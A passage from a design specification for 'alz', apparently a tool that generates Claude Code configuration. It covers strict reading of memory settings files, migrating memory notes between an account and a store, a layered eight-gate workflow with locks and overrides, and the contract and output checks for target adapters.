  are not in <folder>` for the notes the store holds and the active account's memory folder lacks
  (`<folder>` that of the account `alz account which` resolves for Claude, written from `~/`; names
  only, §9.1). The note does not yet say which command carries them over: `alz memory migrate --to
  account` is TASK-153.9.5.3, and the sentence gains its suggestion when that command exists. `alz
  doctor` also warns `warning: .claude/settings.local.json is tracked by git, so its memory setting
  applies to every clone` when git tracks the file and it sets either key. None of these lines is a
  problem, and none changes an exit code.
- In account mode `alz build` and `alz doctor` do not give `memory-migrate` (above): the account
  folder holds the live memory. So `alz build` reads `.claude/settings.local.json` too, for that
  decision alone. `alz check` never reads it, because the Stop hook runs `check`.

**Reading the settings files.** The mode reads two files of the repository, through the
repository-root capability, and one variable. Each file is opened one component at a time without
following a link (and without blocking on a pipe), must be a regular file, and is read to at most 1
MiB; a link, a folder, a pipe or a longer file is not read, and for `.claude/settings.local.json`
the mode is then `unknown (<file> <reason>)`, never a guess. The user settings of an account lie in an
account folder, where alz reads names only (§9.1), so they are not read: the mode does not see a
user-scope `autoMemoryEnabled` or `autoMemoryDirectory`, and `alz ls --live` is how to see what Claude
reports. Managed settings and `--settings` are not read either.
- The content is untrusted and parsed strictly: one JSON document (a leading UTF-8 byte order mark is
  dropped), whose top level is an object, and only the top-level keys `autoMemoryDirectory` (a
  string) and `autoMemoryEnabled` (a boolean) are looked at. alz reads it with its strict JSON
  reading (§5.3 "Reading the lock").
- Claude Code 2.1.326 ignores a whole settings file that is not valid, and applies the lower scopes
  (target-facts §19.1, SMOKE 2026-12-02). alz does the same, and only, for what was observed: text
  that is not JSON by plain syntax (truncated text, a comment, a trailing comma), a top level that
  is not an object, and either key with a value of the wrong type (a number, an object, an array, a
  string for the boolean, and `null`). Such a file contributes no values, so the mode is what the
  other scopes say, and doctor, `alz ls` and `alz memory use` add `note: <file> <why>; Claude ignores
  the whole file, so it sets no memory key`. alz checks only these two keys, so a file that Claude
  ignores for another key's value is not seen.
- A file that alz's strict reading refuses although Claude's `JSON.parse` may read it is not called
  ignored, because what Claude does with it was not observed. That is a key repeated in an object
  (Claude takes the last, alz does not choose), an escape of a surrogate without its partner, a
  number that overflows a float (`1e400`), nesting beyond 127 levels, and bytes that are not UTF-8.
  The file is then unreadable, as a link is: the mode is `unknown (<file> <reason>)`, with the reason
  `repeats a key, which alz does not accept` or `holds something alz's strict JSON reading refuses and
  Claude may accept`.
- A committed `.claude/settings.json` whose content was not read, for any of these reasons or because
  it is a link, leaves the mode `unknown` too: the store is not assumed. One that Claude ignores
  whole holds nothing, so Claude uses no store and the mode is what the local file and the default
  say (with the note). When the committed file is absent (the build has not written it) or does not
  set `autoMemoryDirectory`, the project scope holds the store, because the build writes that key
  from `memory.id`. The committed file's `autoMemoryEnabled` counts. `alz build`, which decides
  `memory-migrate` before it writes, takes the committed file from the build it has rendered, not
  from the disk.
- `CLAUDE_CODE_DISABLE_AUTO_MEMORY` counts only as `1`; the docs name that value, other values are
  not observed.
- In a linked worktree Claude reads `settings.local.json` at the main checkout's root
  (target-facts §19.1), which alz does not open from the worktree: the mode there is `unknown`, and
  `alz memory use` says that the file to edit is the one at the root of the main checkout, not the
  worktree's, and that alz does not look there.
- `alz doctor` and `alz memory use` ask git (`git ls-files --error-unmatch`, no shell, with
  `core.fsmonitor` off and literal pathspecs, §9.4) whether the local file is tracked; no git, no
  repository or no answer is *not known*, never a warning.

**Moving memory back to an account.** *(Planned, TASK-153.9.5, decision-52. The plan, the widened
*same* rule and the round-trip law below are built in the core, TASK-153.9.5.1; the command
`alz memory migrate --to account` and its writer are TASK-153.9.5.3.)* The plan of
`alz memory migrate` runs in either direction with the same rules (**The plan**, **Provenance**
and **Secrets** above). Going to an account, the source folder is the store: its notes, regular files
directly in it that pass the note name rule, never `handoff/`, `inbox/` or `.alz/`; the target is the
`projects/<key>/memory/` folder of one account folder, the one `alz account which` resolves for
`claude` or the one `--account <name>` names, never several in a run. Provenance records the store
path written from `~/`. The store's index lines merge into the account's `MEMORY.md`. The account's
`MEMORY.md` is secret-scanned too, because its backup goes into the store (not the account): a
finding leaves it as it is, the plan names the rule and never the text, and the run exits 1; and one
that is a link or not a regular file is never replaced, and the plan says so. A plan to an account
starts its digest with the direction and the real path of the account's key folder, so a plan for
one account never applies to another account or to the store; a plan to the store has the digest it
had before.

*Round trips.* A note and the same note with only the provenance keys alz added count as the same
note, in both directions. Call a note A an *unedited copy* of a note N when A is exactly the bytes
that **Provenance** writes for N: the two keys directly after the opening line, or a frontmatter of
their own, with the path in `alz_migrated_from` written from `~/` as provenance writes it, and
`alz_source_sha256` the SHA-256 of N. The target's note T and the source's note S are the *same*
when any of these holds:
1. their bytes are equal;
2. T records S's SHA-256 in `alz_source_sha256`: T is a copy of S, perhaps edited since, and the
   target keeps the version it has (decision-51);
3. S is an unedited copy of T;
4. S is an unedited copy of the note that T records as its source, whether T was edited since or
   not and whichever path either copy records: two copies of one note differ in the path and
   nothing else;
5. S records the SHA-256 of T, or the hash that T records, and S and T are equal once the lines of
   the two provenance keys, with their indented continuation lines, are taken out of both
   frontmatters: a note that had key lines of its own, which provenance drops and replaces, differs
   from its copy in nothing else.

Copying a note across and back, with no edit in between, plans nothing on the second leg. A note
edited since it was copied is none of these from the source side, so it is kept both ways, never
lost and never overwritten. A copy edited between round trips, once copied the other way, leaves one
extra note in the target (kept both), and a further round trip then adds nothing: the notes
converge.

**Extension points.** *(Planned, TASK-153.7.)* Later features plug in without changing the above: a memory provider (an
external store that supplies the store path and the restore command, behind a versioned contract like
§8.0's), migration of existing memory (above; Claude's auto memory goes into the store itself, not
`inbox/`, decision-51), a digest of transcripts into candidate notes, curate and forget with a
backup, and per-worktree resources for parallel agents. Each of them that reads an account folder
needs its own owner decision, because §9.1 forbids it otherwise; migration's is decision-51.
Migration is the contract's first verb: planning is the core's pure function above, and a provider
receives the notes alz read and the plan, and stores them its own way. The account-folder read
stays in alz, so §9.1's exception never extends to a provider.

### 7.15 Workflow (partly planned)

The section, its eight gates, its merge and its rendering are built (TASK-185.6, TASK-185.14;
decision-57, decision-58, decision-59). The hooks (TASK-185.7 and TASK-185.9), the gate records
(TASK-185.7) and the `review` key (TASK-56) are planned, and this section marks each of them. The
workflow section says how work moves from its sources to release: the
gates of a change in their order, the agents of each phase, which gates the owner approves, the
coverage the plan and verify gates need, which agents may read hidden scenarios, what a code edit
without an approved change does, and when reviews run. The personal layer's gr-spec skill describes
the method in prose; this section is what alz validates, merges across the stack, renders and
reports, so that a client or a repository can see and adjust it. The spec commands of §9.6 read it.

**Gates.** A change passes eight gates, in this order, as the gr-spec skill numbers them. Their set,
ids and order are fixed, because the commands and hooks give each its meaning: a layer configures a
gate, and cannot add, remove or reorder one. A change records a gate that does not apply to it, such
as the contract gate of a change without a contract change, as not applicable (gr-spec §5). The
design gate applies to every change except one on the fast lane (§9.6 "Design"), which may record
it as not applicable with a reason that the owner approves where the gate needs the owner ("Gate
records"; decision-59).

| Number | Id | Gate | Its phase |
| --- | --- | --- | --- |
| 1 | `sources` | Sources ready | intake of every source the change uses |
| 2 | `spec` | Spec ready | requirements, deltas and clarification |
| 3 | `design` | Design ready | the change's architecture design, `design.md`, and the requirements it addresses |
| 4 | `contract` | Contract ready | the contract, its journeys and the mock |
| 5 | `plan` | Plan ready | the tasks and their coverage |
| 6 | `build` | Build | tests first, then code |
| 7 | `verify` | Verified | traceability, drift, journeys, hidden scenarios and the review |
| 8 | `release` | Released | the release, then the archive |

The design gate follows the spec gate, because a design answers approved requirements, and comes
before the contract, the plan and the code, which build on it. The spec commands check what a
program can: at the spec and design gates `alz spec lint --change <id> --gate <gate>` reports no
error, and at the plan and verify gates `alz spec trace` meets the gate's thresholds (§9.6 "Gates").

**The section.** A layer sets `workflow` in its `layer.yaml` (§5.1). An example with every field:

```yaml
workflow:
  gates:
    sources:  { agents: [designer, domain-expert] }
    spec:     { agents: [domain-expert], checks: [spec-review, domain-review], owner: true }
    design:
      agents: [architect]
      checks: [architect-review, security-reviewer, domain-review]
      owner: true
    contract: { agents: [api-architect], checks: [api-review] }
    plan:     { agents: [engineering-manager], owner: true, coverage: { tasks: 100 } }
    build:    { agents: [backend-engineer, frontend-engineer] }
    verify:
      agents: [qa-engineer]
      coverage: { tasks: 100, tests: 100, operations: 100, journeys: 100, scenarios: 100 }
    release:  { agents: [release-engineer, domain-expert] }
  hidden_scenarios:
    readers: [qa-engineer]           # the only agents that may read specs/scenarios/
    main_session: false              # true lets the main session read them too
  edits: warn                        # off | warn | block: a code edit before the design gate
  review:                            # planned (TASK-56.1): alz refuses it until its schema is built
    unit: parent
    reviewers:
      - agent: architect-review
        when: always
    blocks: done
  locked:                            # as the personal layer locks them (decision-59)
    - gates.spec.owner
    - gates.spec.checks
    - gates.design.owner
    - gates.design.checks
    - gates.plan.owner
    - hidden_scenarios
  overrides:
    - key: gates.verify.coverage.journeys
      reason: the client publishes no executable journeys yet
```

Each error here is `layer` at `<layer>:layer.yaml`, names the field by its key path and never prints
its value (§5.1 "Field rules"):
- `workflow` is a mapping with only `gates`, `hidden_scenarios`, `edits`, `review`, `locked` and
  `overrides`. A field that is null counts as absent, as in the rest of the manifest.
- `gates` is a mapping whose keys are gate ids, and each gate a mapping with only `agents`,
  `checks`, `owner` and `coverage`.
- `agents` names the agents that work in the gate's phase; `checks` the agents that review the
  phase's work in a fresh context before the gate passes, each of which must report no blocker.
  Each is a list of 0 to 32 agent names (§7.2 `name`), or a change to the list as an overlay
  writes one (§7.2): `+[…]` adds, `-[…]` removes and `[…]` replaces.
- `owner` is `true` or `false`: whether the gate needs the owner's approval.
- `coverage` maps a measure to a whole number from 0 to 100, the percent of the change's
  requirements it must cover (§9.6 "Trace"); a float without a fractional part counts as whole
  (§5.2). The plan gate takes `tasks`, and the verify gate `tasks`, `tests`, `operations`,
  `journeys` and `scenarios`; the other gates take none.
- `hidden_scenarios` is a mapping with only `readers`, a list of agent names in the forms of
  `agents`, and `main_session`, `true` or `false`: whether the main session, which runs as no
  agent, may read hidden scenarios too.
- `edits` is `off`, `warn` or `block` ("Hooks", below).
- `review` follows "Review", below. Until TASK-56.2 builds its schema, a `review` that is not null
  is the error `workflow.review is not read by this version of alz: the schema of the review key is
  not built yet`, and a key path of `review` in `locked` or `overrides` is refused like any other
  path that names no setting.
- `locked` is a list of 0 to 64 key paths, each of which names a setting or the start of one. `overrides` is a list of 0 to 64 mappings with only
  `key`, a key path, and `reason`: required text, not empty once white space is trimmed, of at most
  500 characters and without control or format characters, which alz never prints. A key path
  appears in one layer's `overrides` at most once.
- A *key path* names one setting: `gates.<gate>.agents`, `gates.<gate>.checks`,
  `gates.<gate>.owner`, `gates.<gate>.coverage.<measure>` for a measure the gate takes,
  `hidden_scenarios.readers`, `hidden_scenarios.main_session`, `edits`, or (planned, TASK-56.2) a key
  of `review` that TASK-56.1 names (such as `review.unit` and `review.reviewers.<agent>`). In `locked`
  a path may also stop early, such as `gates.spec` or `hidden_scenarios`, and then stands for every
  key path below it. A key path is read as at most 128 bytes split at `.`, and compared with the
  fixed list of settings.
- An agent list is counted as written: a YAML list by its items, an edit written as text by the
  items of all its segments, each one counted even when it repeats another.

Only layers set `workflow`. The repository's stack manifest (§5.2) does not take it: a repository
sets it in its own layer's `.layer/layer.yaml`, the most specific one. Any layer may set it, public
ones included, since it holds agent names, numbers and reasons, and the leak guard (§9.2) reads a
public layer's `layer.yaml` as it reads the rest of the layer. `workflow` is a new field of a
layer's `layer.yaml`, so a layer that sets it needs the minor release that adds it; an older alz
refuses the layer, because the field is unknown (§5.1).

**Defaults.** A key that no layer sets has its default: `owner` is `true` for `spec`, `design` and
`plan` and `false` for the other gates, each measure a gate takes has the threshold 100, `edits` is
`warn`, `main_session` is `false`, and every list is empty. So no session and no agent may read
hidden scenarios, the owner's main session included, until a layer lists it, and alz names no agent
itself: the layers that carry the agents name them. So the checks of the spec and design gates are
empty by default. The personal layer sets them, `spec-review` and `domain-review` for the spec gate
and `architect-review`, `security-reviewer` and `domain-review` for the design gate, and locks them
("Locks"; decision-59, an owner decision of 2026-12-31). A stack without the personal layer names
its own reviewers, and alz never renders an agent that no layer named.

**Merging.** Layers apply in stack order, from the most general. A key starts at its default, and
each layer that sets it changes it: a scalar is replaced, and a list changes as its form says. A
layer may, without an override:
- set a key that no earlier layer set;
- tighten a key: `owner` from `false` to `true`, a `coverage` threshold up, an agent added to
  `agents` or `checks`, a reader removed from `hidden_scenarios.readers`, `main_session` from `true`
  to `false`, `edits` towards `block`
  (`off`, then `warn`, then `block`), and a change to `review` that "Review" calls tightening;
- set a key to the value it has already.

Every other change to a key that an earlier layer set is an *override*, such as `owner: false` on
the spec gate, a lower threshold, an agent removed from a phase or a reader added: the layer lists
the key path in its own `overrides`, with its reason. Without the entry the change is the error
`workflow`, which names the layer, the key path and the layer that set the value before, and the
build writes nothing. `alz lint` and `alz build` report each override as the warning `workflow`,
naming the layer and the key path, so a review of the stack sees every weakened gate. An entry that
weakens nothing an earlier layer set is the warning `workflow`,
`overrides[<n>] changes nothing an earlier layer set; remove it`: that is an entry whose key the layer
does not change, changes only to a stricter or the same value, or sets first (a layer that sets a key
no earlier layer set weakens no default, and needs no entry). An entry is used up when it lets a
weakening through, and also when a lock stops the change, so the lock's error is the only one.
The error is `layer '<layer>' weakens <key path>, which layer '<before>' set; list it in
workflow.overrides with a reason`, the override warning is `override: layer '<layer>' weakens <key
path>, which layer '<before>' set`, and each is at `<layer>:layer.yaml` without a line. A value that
is refused leaves the key as it was. A layer that sets a key to the value it has leaves the layer
that set it as the one that did, or is itself that layer when the key was still at its default. Defaults bind only where no layer
sets a key: a layer that wants a gate fixed for every layer below it sets the key and locks it.

**Locks.** A key path in a layer's `locked` is locked for every later layer, whether or not that
layer sets the key. A later layer may still tighten a locked key; any other change to it is the
error `workflow`, override or not, naming the locking layer. A lock cannot be lifted, because the
`locked` lists of all layers add up. A lock binds only later layers, never the layer that writes it.
A lock on a key that no earlier layer set binds the key at its value so far, the default, so a
later layer may tighten it and may not weaken it. The error is `layer '<layer>' cannot change <key
path>: layer '<locker>' locked it, and a locked key can only be tightened`, at `<layer>:layer.yaml`. The personal layer locks the owner approval of the
`spec`, `design` and `plan` gates and the checks of the `spec` and `design` gates this way
(decision-58, decision-59): a later layer may add a reviewer to those checks, and may neither remove
one nor waive the owner. A personal or client layer locks the prefix `hidden_scenarios`, which
covers `readers` and `main_session`, as it locks hooks (§7.5) and deny rules (§7.6). Hidden
scenarios are denied by default to every session and agent, the owner's main session included, so a
lock of the readers alone would leave `main_session: true` open to a repository's own layer, which no
earlier layer set or locked.

**Two parts.** The effective workflow has two parts, which take effect separately. The *gates*
(`gates`, `hidden_scenarios` and `edits`) take effect when some layer sets a key of one of them; the
*review* takes effect when some layer sets a key of `review`. A part that no layer sets adds nothing
to the output, and the spec commands then use the defaults above. A stack without `workflow`
builds the same bytes as before. A repository without a spec store, such as a tool's own
repository, will set only `workflow.review`; that becomes possible when TASK-56.2 builds the
`review` schema and lifts the refusal described under "The section", and until then such a
repository sets no `workflow`.

**Rendering.** (Built, TASK-185.6 and TASK-185.14.) For each part that takes effect, the
build appends a generated Workflow section to `AGENTS.md`, after the Project memory section (§7.14)
and before the generated
Commits section (§7.12) when there is one: the gates in order, each with its agents, its checks,
whether the owner approves it and its thresholds; the readers of hidden scenarios; what a code edit
under an unapproved change does; and (planned, TASK-56.4) the review. `AGENTS.md` is the file that
the change commands of the personal layer read; nothing else is written for the gates part until
the hooks below. It is derived from layer content only, counts towards the instruction budgets, and
cannot be replaced or removed by a layer. The header names the `layer.yaml` of each layer that set a
key of the gates part. The gates part reads, with `<names>` the agents as `` `a`, `b` `` or `none`:

```markdown
## Workflow

A change passes these gates in order. A gate passes only when each agent of its checks reports no blocker and, where it needs the owner, the owner has approved it.

1. Sources ready (`sources`): agents <names>; checks <names>; owner approval not needed
2. Spec ready (`spec`): agents <names>; checks <names>; owner approval required
3. Design ready (`design`): agents <names>; checks <names>; owner approval required
…
5. Plan ready (`plan`): agents <names>; checks <names>; owner approval required; coverage: tasks 100%
…
7. Verified (`verify`): agents <names>; checks <names>; owner approval not needed; coverage: tasks 100%, tests 100%, operations 100%, journeys 100%, scenarios 100%
8. Released (`release`): agents <names>; checks <names>; owner approval not needed

- Hidden scenarios (`specs/scenarios/`): agents that may read them: <names>; the main session may not read them.
- Code edits under a task whose change has not passed the design gate: warn.
```

All eight gates are listed, the thresholds only for the gates that take them (in the order of the
table of measures: `tasks`, `tests`, `operations`, `journeys`, `scenarios`). The main-session clause
reads `the main session may read them too` when `main_session` is `true`, and the last line ends
`: not checked.` for `off`, `: warn.` and `: refused.` for `block`. The golden tree of
`fixtures/42-workflow` holds the exact bytes.

`alz doctor` shows the effective workflow when the gates part takes effect: a line `workflow:`, then
for each setting, in the order of the gates, `  <key path>: <value> (<source>)`, where the value is
the agents joined by `, ` (or `none`), `true`, `false`, a whole number or the `edits` word, and the
source is `layer <name>`, or `default`, with `, locked by layer <name>` when a lock covers the key;
then `  lock: <path> (layer <name>)` for each lock and `  override: <key path> (layer <name>)` for each
override that let a weakening through. It never prints a reason. `alz lint` of a repository
reports the merge diagnostics above for the resolved stack; `alz lint --layer` checks one layer's
schema only, as it leaves out the other links to more general layers (§10). A stack that sets
`workflow` changes the generated `AGENTS.md` and, with the hooks below, the generated settings, so
the release that builds it is a minor release whose release note says so; the lock's format does
not change. The design gate (TASK-185.14) changes the section for every stack that sets
`workflow`: a line for the design gate, gates 4 to 8 renumbered, and an edits line that names the
design gate. A layer that sets `gates.design`, or locks a key path under it, needs the alz that adds
the gate; an older alz refuses the layer, because the gate id is unknown to it.

**Hooks.** (Planned, TASK-185.7, TASK-185.9.) When the gates take effect, the build adds three hooks for
each target that can run them:
- at session start, a brief that names the active change of the claimed task and its number of
  open clarification markers;
- before an edit or a write of a code file under a task whose change has not passed the design
  gate, a warning that names the gate (`edits: warn`) or a refusal (`edits: block`, TASK-185.9);
  `off` adds no hook. A change has passed the design gate when the records of its spec gate and its
  design gate both count as passed ("Gate records"), and on the fast lane a design gate recorded as
  not applicable counts when its record does. A change on the fast lane is treated like any other,
  and a change is on it only as §9.6 "Design" says, so deleting `proposal.md` lifts no warning or
  refusal. The hook keys on the design gate, not the spec gate, so that no code is written before
  the design is approved (decision-59);
- before a read, a search or a shell command that reaches `specs/scenarios/`, a refusal for every
  agent that `hidden_scenarios.readers` does not list, and for the main session unless
  `main_session` is `true`.

They rely on facts that `docs/target-facts.md` does not hold yet, such as whether a hook's input
names the agent that runs (TASK-39); TASK-185.7 records them first, and no hook is built on a fact
it has not recorded. Which files are code, and how a hook finds the claimed task and its change,
are TASK-185.7's.

**Gate records.** (Planned, TASK-185.7.) The gr-spec skill records each gate of a change as one
line in the notes of the change's parent task:
`Gate <n> <name>: passed <yyyy-mm-dd>; evidence <…>; owner <comment link or n/a>`, or for a gate
that does not apply `Gate <n> <name>: not applicable; <reason>`, followed by `; owner <comment link>`
when the gate needs the owner. alz reads such a line (TASK-185.7) by its start `Gate `, its number
from 1 to 8, its name, which is the name the table of "Gates" gives that number, and, after the
first `: `, the words `passed ` or `not applicable`. A line whose name is not its number's, such as
one written before the design gate became gate 3, counts as no record, so a record is never read as
another gate's. For a gate whose effective `owner` is `true`, a record counts only when it names the
owner's approval: a passed record whose `owner` is not `n/a`, or a not-applicable record that ends
with `; owner <comment link>`, read at the last `; owner ` of the line, where `owner n/a` never
counts. For a gate whose `owner` is `false`, a passed or a not-applicable record counts as it is.
The spec gate always applies, since every change has deltas, so a not-applicable record of it never
counts, and one of the design gate counts only on the fast lane (§9.6 "Design"). So no record
waives a gate that needs the owner without the owner. alz never writes a record.

**Review.** (Planned, TASK-56.1 to TASK-56.4; the key is refused until then.) The review policy of TASK-56 is the `review` key of this section, not a section of its
own (decision-57): one policy says when reviews run, for every unit of work, inside a change or
outside one. TASK-56.1 specifies its schema (the unit, the reviewers with their `when` conditions,
and what a review blocks), its default, its rendering and its lint, within these rules:
- It lives at `workflow.review` in a layer's `layer.yaml`, which settles TASK-56.1's choice
  between a `review:` key and a file of its own.
- TASK-56's `gate: done | commit` is written `blocks: done | commit`, because `gates` names the
  gates of a change.
- A reviewer that TASK-56 marks `locked: true` is locked here by the key path
  `review.reviewers.<agent>` in `locked`, and the review merges as "Merging" and "Locks" say: a
  later layer adds a reviewer or widens its conditions freely; removing or narrowing one, locked
  or not, is an override, and for a locked one an error.
- Inside a change, the review of the unit `parent`, the change's parent task, belongs to the verify
  gate: the reviewers read the spec-verify report, and the gate passes only when they report no
  blocker. The gr-spec default, one fresh-context review per change and never one per subtask, is
  `unit: parent`. A gate's `checks` are that gate's own fresh-context checks, such as the spec
  review at the spec gate or the design reviews at the design gate, and are not the code review.
- Outside a change, such as a fix that restores a requirement or work in a repository without a
  spec store, the review gates its unit as TASK-56 says.

---

## 8. Target adapters

Each adapter maps the resolved neutral model onto native files. An adapter is a pure function
on a versioned model behind a contract (§8.0), so a new target needs no change to the core.
Until TASK-108 the core calls the one adapter, Claude's, directly.

**What an adapter may rely on** (TASK-55.6, TASK-112). Every adapter relies only on what
`docs/target-facts.md` records about the tool, and adds no output that rests on a fact that is
UNVERIFIED there. The Claude adapter's output includes output that rests on a row still marked
UNVERIFIED. Each such row gets a docs task that verifies it, and no new output is added on it until it is verified.
Today those rows are:
- relative paths in `permissions.additionalDirectories` (target-facts §7c);
- how Claude treats a settings key it does not know (target-facts §7).

The three permission floor keys (§7.6) are written once target-facts records them (TASK-76).

**Targets without an adapter** (decision-40, TASK-106). Only the Claude adapter exists. A
manifest whose `targets` holds `codex` is the error `target` at `layer.yaml`, with the message
`the 'codex' adapter is not implemented yet (implemented: claude)`, and keeps that message and
its exit code until the Codex adapter exists (TASK-126, on the contract of §8.0). A target id (§5.2 **Target ids**) that
no registered adapter renders, other than `codex`, is the error `target` at `layer.yaml`, with
the message `no adapter for '<id>' (available: <ids>)`, where `<ids>` are the registered
adapters' ids in name order joined with `, `: today `no adapter for 'antigravity' (available:
claude)`. Each such target is reported once, and the build writes nothing.

### 8.0 Adapter contract

decision-40. This section is the contract that TASK-105 to TASK-112 and TASK-127 build; each
paragraph names the task that makes it true. Until then the code does what the rest of §8 says.
Each of those tasks keeps the generated output byte for byte the same, which the acceptance suite
and `alz check` on this repository prove. The Rust names are those of the contract crate
`alz-adapter`; the tasks' plans settle the rest.

**Model.** (TASK-105, TASK-107) The core gives an adapter a neutral model: the merged layers for
one target, as §7.1 to §7.10 define them. It holds the agents for that target with that target's
native fields, the skills, commands, slot stubs, rules, hooks with their scripts, permissions,
enabled MCP servers, models resolved for the target and the target's own native settings, with
the sources that each generated header names (§4.3). `AGENTS.md` (§7.1, §7.12), passthrough files
(§7.11) and accounts (§7.13) stay the core's and are not in the model. The model has a version,
`major.minor`; this spec defines model 1.0. A minor version only adds to the model, and a major
version may change or remove. Model 1.0 has four kinds of security item:
- each deny rule of the merged permissions (§7.6);
- each floor field of §7.6 that is set;
- the `default_mode` floor (§7.6), when a layer sets `floor: true` and it is not refused: the
  merged mode is never looser than the strictest floor;
- each locked hook (§7.5) that runs on the target: every one with a neutral event, and one with a
  target's own event (`<target>:<Event>`) on that target only. Its `on_fail` is part of the item:
  a locked hook with `on_fail: deny` on an event where the target cannot block is not expressed
  (on Claude: `stop`, `subagent_stop` and `post_tool`, §8.1). That takes effect with TASK-127,
  together with the opt-out of §7.6; until then such a hook gets the warning `hook-on-fail` as
  any hook does.

Each item holds the layers that set it: for a deny rule or a floor field each layer that declares
it, for the `default_mode` floor each layer whose floor is in force, and for a locked hook the one
layer that defines it.

**Descriptor.** (TASK-105, TASK-108, TASK-110, TASK-112) Each adapter states, as static data:
- its target id (§5.2) and the model version it is built for;
- the verified range of the tool's versions, which `alz doctor` checks;
- its territory: the files and folders it may write;
- its managed folders (§4.3), its protected patterns (§4.5) and the files it always adopts (§4.3);
- its native vocabulary: its settings keys with their types, its first-class, reserved and floor
  keys with their order (§7.9), its native agent fields (§7.2) and its native hook events (§7.5);
- its facts file, which records the tool's facts the adapter relies on (§8 **What an adapter may
  rely on**).

§8.1 gives the Claude adapter's values.

**Rendering.** (TASK-105, TASK-108) An adapter is a pure function: from the model and a context
it returns its output, and does nothing else. It never reads or writes a file, starts a process,
or reads the environment or the clock, so the same model and context give the same output. The
context holds what the stack manifest says that is not a layer item: the additional directories,
`workspace.hub` first and then `workspace.add_dirs` (§5.2), and, when the manifest sets `memory`,
the project store's path written from `~/` with a trailing `/` (§7.14; TASK-153.3). The core
decides the store, because its client segment needs the layers' kinds, visibilities and places. In Rust:

```rust
pub trait Adapter {
    /// The adapter's static data.
    fn descriptor(&self) -> &Descriptor;
    /// The files, diagnostics and coverage report for one target.
    fn render(&self, model: &Model, context: &Context) -> Output;
}
```

The trait is public, not sealed. The `alz` binary chooses the adapters it registers; it
registers `claude`. An adapter built for another major version of the model, or for a later
minor version than the core's, is refused when it is registered; for an adapter built into alz
that is a compile error. Each target of `targets` is rendered by its own adapter, in the order of
`targets`.

**Output.** (TASK-105, TASK-108) An adapter returns files, diagnostics and a coverage report
(below). Each file has a path relative to the repository and one of four kinds of content:
- `Json`: a JSON value, written by the core's stable JSON emitter with keys in name order (§6);
  no header (§4.3).
- `Markdown`: a body text and an optional frontmatter, which is either a YAML mapping written by
  §10.2's emitter or the frontmatter text of a layer file kept byte for byte (a skill's
  `SKILL.md`, §8.1), and the sources of its header. The core writes the header of §4.3: an HTML
  comment line first when there is no frontmatter, and a YAML comment line right after the
  opening `---` when there is. An adapter has no way to write or change the header.
- `Toml`: a TOML value. The core's TOML emitter and the header of a TOML file come with the first
  adapter that writes TOML (the Codex adapter, TASK-126).
- `Bytes`: bytes kept as they are, with an executable bit; no header (copied skill files, hook
  scripts).

A diagnostic has a level (error, warning or note), a code (§10.1 **Adapter codes.**), optionally
the layer file it is about, and a message. The message is untrusted text, which the core strips
(class 1 of §10.1). An error from an adapter fails the build like any other error.

**Output checks.** (TASK-109) The core checks every adapter's output before anything is written.
Each failure is the error `target`, without `<where>`; its message names the adapter's id, the
rule and, for a path, the path stripped (class 1), and the build writes nothing (§4.3, the
writing rule). The core refuses:
- a path that is not a safe relative path: empty, absolute, with a `\`, with an empty, `.`, `..`
  or `.git` segment, or with a control or format character (class 1);
- a path outside the adapter's territory: neither a file of the territory nor below one of its
  folders;
- a path that only the core writes: `AGENTS.md`, `layer.yaml`, `layer.lock`, or a path below
  `.layer/` or `.git/`, each matched as §4.5 matches protected paths;
- more than 10000 files, a file of more than 16 MiB, or more than 256 MiB in all;
- a diagnostic code that is not one of the adapter's codes (§10.1 **Adapter codes.**);
- a coverage report that leaves out a security item of the model, names an item the model does
  not hold, or names one item twice.

Output that passes goes on as today: a file at a protected path is dropped with the warning
`protected` (§4.5), two files at one path are the error `collision` (§4.3), and a passthrough
file at a generated path is the error `passthrough` (§7.11). The core merges a target's native
settings with the key rules of the adapter's descriptor, so the security floor (§7.6, §7.9, §9.3)
stays the core's (TASK-110).

**Coverage report.** (TASK-109) For each security item of the model, the adapter states how its
output enforces the item on the tool:
- `expressed`: as the model states it;
- `approximated`: at least as strictly, in another form, such as a broader deny rule; the adapter
  says how in a warning with one of its own codes;
- `not expressed`: anything else.

The core cannot check what a native key means, only that every item is accounted for; the facts
check (§8 **What an adapter may rely on**) and review check the mapping. An item of a kind that a
later minor version of the model adds is left out of the report of an adapter built for an earlier
version, so a layer that uses it fails the build on that target until the adapter supports it.
The Claude adapter reports every item as expressed, except, from TASK-127, a locked hook with
`on_fail: deny` on `stop`, `subagent_stop` or `post_tool`, which it reports as not expressed.

**Security items a target cannot enforce.** (TASK-127) An item reported `not expressed` is the
error `target` at `<layer>:permissions.yaml`, never a warning, once for each layer that set the
item and does not opt that target out of it (§7.6 **Targets that cannot enforce an item**). The
message names the item and the target:
- a deny rule: `the '<target>' adapter cannot express the deny rule '<rule>' of layer <layer>;
  remove the target, or list the rule under unenforced.<target>.deny in that layer's
  permissions.yaml`, with the rule stripped (class 1);
- a floor field: `the '<target>' adapter cannot express the floor field <field> of layer <layer>;
  remove the target, or list the field under unenforced.<target>.floor_fields in that layer's
  permissions.yaml`;
- the `default_mode` floor: `the '<target>' adapter cannot express the default_mode floor
  <mode> of layer <layer>; remove the target, or set unenforced.<target>.default_mode to true in
  that layer's permissions.yaml`;
- a locked hook: `the '<target>' adapter cannot express the locked hook <id> of layer <layer>;
  remove the target, or list the hook under unenforced.<target>.hooks in that layer's
  permissions.yaml`, with the id quoted as a key (§10.1).

When every layer that set the item opts the target out of it, the build goes on without the item
on that target and reports nothing for it.

### 8.1 `claude` adapter
| Neutral item | Output |
|---|---|
| Instructions | `CLAUDE.md` = `@AGENTS.md` + Claude-only block |
| Agents | `.claude/agents/<name>.md` (map neutral tools/skills/model/isolation/memory to native frontmatter) |
| Skills / commands | `.claude/skills/<name>/` |
| Hooks | `.claude/settings.json` → `hooks`, scripts in `.claude/hooks/` |
| Permissions | `.claude/settings.json` → `permissions` |
| MCP | `.mcp.json` (only enabled ids) |
| Models | resolved into agent frontmatter; default in `settings.json` |

What the adapter writes for each item (TASK-55.6). Every YAML part is written by §10.2's
emitter and every JSON file by the stable JSON emitter, with keys in name order (§6). The
target-facts section each item relies on is given in brackets.
- **`CLAUDE.md`** [§3]: the header with `AGENTS.md` and each `CLAUDE.extra.md` as sources, a blank
  line, `@AGENTS.md`, and, when a layer has a `targets/claude/CLAUDE.extra.md`, a blank line,
  `## Claude-specific` and each extra text in stack order, separated by blank lines. The file ends
  with one line feed.
- **Agents** [§1]: an agent whose `targets` is absent or holds `claude`
  becomes `.claude/agents/<name>.md`. Its frontmatter has `name`, then `description`, then:
  - `tools`, the native names joined with `, ` without duplicates. A scope is dropped with the
